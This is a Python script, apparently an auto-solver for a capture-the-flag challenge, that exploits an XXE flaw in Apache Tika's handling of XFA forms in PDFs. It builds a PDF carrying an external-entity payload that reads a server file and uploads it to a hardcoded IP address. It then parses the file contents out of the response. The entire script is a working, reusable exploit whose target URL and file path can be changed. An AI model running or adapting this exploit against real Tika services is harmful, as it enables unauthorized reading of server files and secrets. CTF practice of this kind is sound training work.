#!/usr/bin/env python3
"""
CVE-2025-66516 - Apache Tika XXE via XFA in PDF
Auto-solve script for Wizarat-Si7a CTF challenge
"""

import io
import sys
import requests

# ─── CONFIG ───────────────────────────────────────────────────────────────────
TARGET_URL = "http://209.97.129.35:8080/"   # Change to challenge URL
FLAG_FILE  = "/tmp/flag.txt"
# ──────────────────────────────────────────────────────────────────────────────


def build_xfa_xml(file_path: str) -> str:
    """Build XFA XML with XXE payload targeting file_path."""
    uri = f"file://{file_path}"
    return f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE xdp:xdp [
  <!ENTITY xxe SYSTEM "{uri}">
]>
<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/" xml:lang="en">
<config xmlns="http://www.xfa.org/schema/xci/3.1/">
  <present><pdf><version>1.7</version></pdf></present>
</config>
<template xmlns="http://www.xfa.org/schema/xfa-template/3.3/">
  <subform name="form1" layout="tb">
    <pageSet>
      <pageArea><contentArea/><medium stock="letter"/></pageArea>
    </pageSet>
    <subform>
      <field name="data">
        <ui><textEdit/></ui>
        <value><text>&xxe;</text></value>
      </field>
    </subform>
  </subform>
</template>
<xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/">
  <xfa:data><form1><data>&xxe;</data></form1></xfa:data>
</xfa:datasets>
</xdp:xdp>'''


def build_pdf(xfa_content: str) -> bytes:
    """Wrap XFA XML inside a minimal valid PDF."""
    pdf = io.BytesIO()
    offsets = {}

    def w(data):
        if isinstance(data, str):
            data = data.encode("utf-8")
        pdf.write(data)

    def obj(num):
        offsets[num] = pdf.tell()

    w(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n")

    obj(1); w(b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R /AcroForm 5 0 R >>\nendobj\n")
    obj(2); w(b"2 0 obj\n<< /Type /Pages /Kids [3 0 R] /Count 1 >>\nendobj\n")
    obj(3); w(b"3 0 obj\n<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R >>\nendobj\n")
    obj(4); w(b"4 0 obj\n<< /Length 0 >>\nstream\nendstream\nendobj\n")
    obj(5); w(b"5 0 obj\n<< /Fields [] /XFA 6 0 R /NeedAppearances true >>\nendobj\n")

    xfa_bytes = xfa_content.encode("utf-8")
    obj(6)
    w(f"6 0 obj\n<< /Length {len(xfa_bytes)} >>\nstream\n".encode())
    w(xfa_bytes)
    w(b"\nendstream\nendobj\n")

    xref_pos = pdf.tell()
    w(b"xref\n0 7\n")
    w(b"0000000000 65535 f \n")
    for i in range(1, 7):
        w(f"{offsets[i]:010d} 00000 n \n".encode())
    w(f"trailer\n<< /Size 7 /Root 1 0 R >>\nstartxref\n{xref_pos}\n%%EOF\n".encode())

    return pdf.getvalue()


def exploit(base_url: str, file_path: str) -> str:
    """Generate payload PDF and upload it to extract file_path from the server."""
    print(f"[*] Target   : {base_url}")
    print(f"[*] File     : {file_path}")

    # 1. Build payload
    xfa  = build_xfa_xml(file_path)
    pdf  = build_pdf(xfa)
    print(f"[*] PDF size : {len(pdf)} bytes")

    # 2. Upload to /upload-report
    upload_url = base_url.rstrip("/") + "/upload-report"
    print(f"[*] Uploading to {upload_url} ...")

    resp = requests.post(
        upload_url,
        files={"report": ("exploit.pdf", pdf, "application/pdf")},
        timeout=15,
    )

    if resp.status_code != 200:
        print(f"[-] Server returned HTTP {resp.status_code}")
        sys.exit(1)

    # 3. Extract result from response
    body = resp.text

    # Look for extracted_text between common HTML markers
    import re
    # The template renders extracted_text inside a <pre> or similar tag
    match = re.search(r'extracted[_\-]?text.*?<[^>]+>(.*?)</', body, re.IGNORECASE | re.DOTALL)
    if match:
        result = match.group(1).strip()
    else:
        # Fallback: print full response for manual inspection
        result = body

    return result


def main():
    base_url = TARGET_URL
    if len(sys.argv) > 1:
        base_url = sys.argv[1]

    result = exploit(base_url, FLAG_FILE)

    print("\n" + "=" * 50)
    print("[+] Server response / extracted text:")
    print("=" * 50)
    print(result)
    print("=" * 50)

    # Try to highlight the flag
    import re
    flags = re.findall(r'ST4F1T\{[^}]+\}', result)
    if flags:
        print(f"\n[+] FLAG: {flags[0]}")
    else:
        print("\n[!] Flag pattern not found — check the full output above.")


if __name__ == "__main__":
    main()
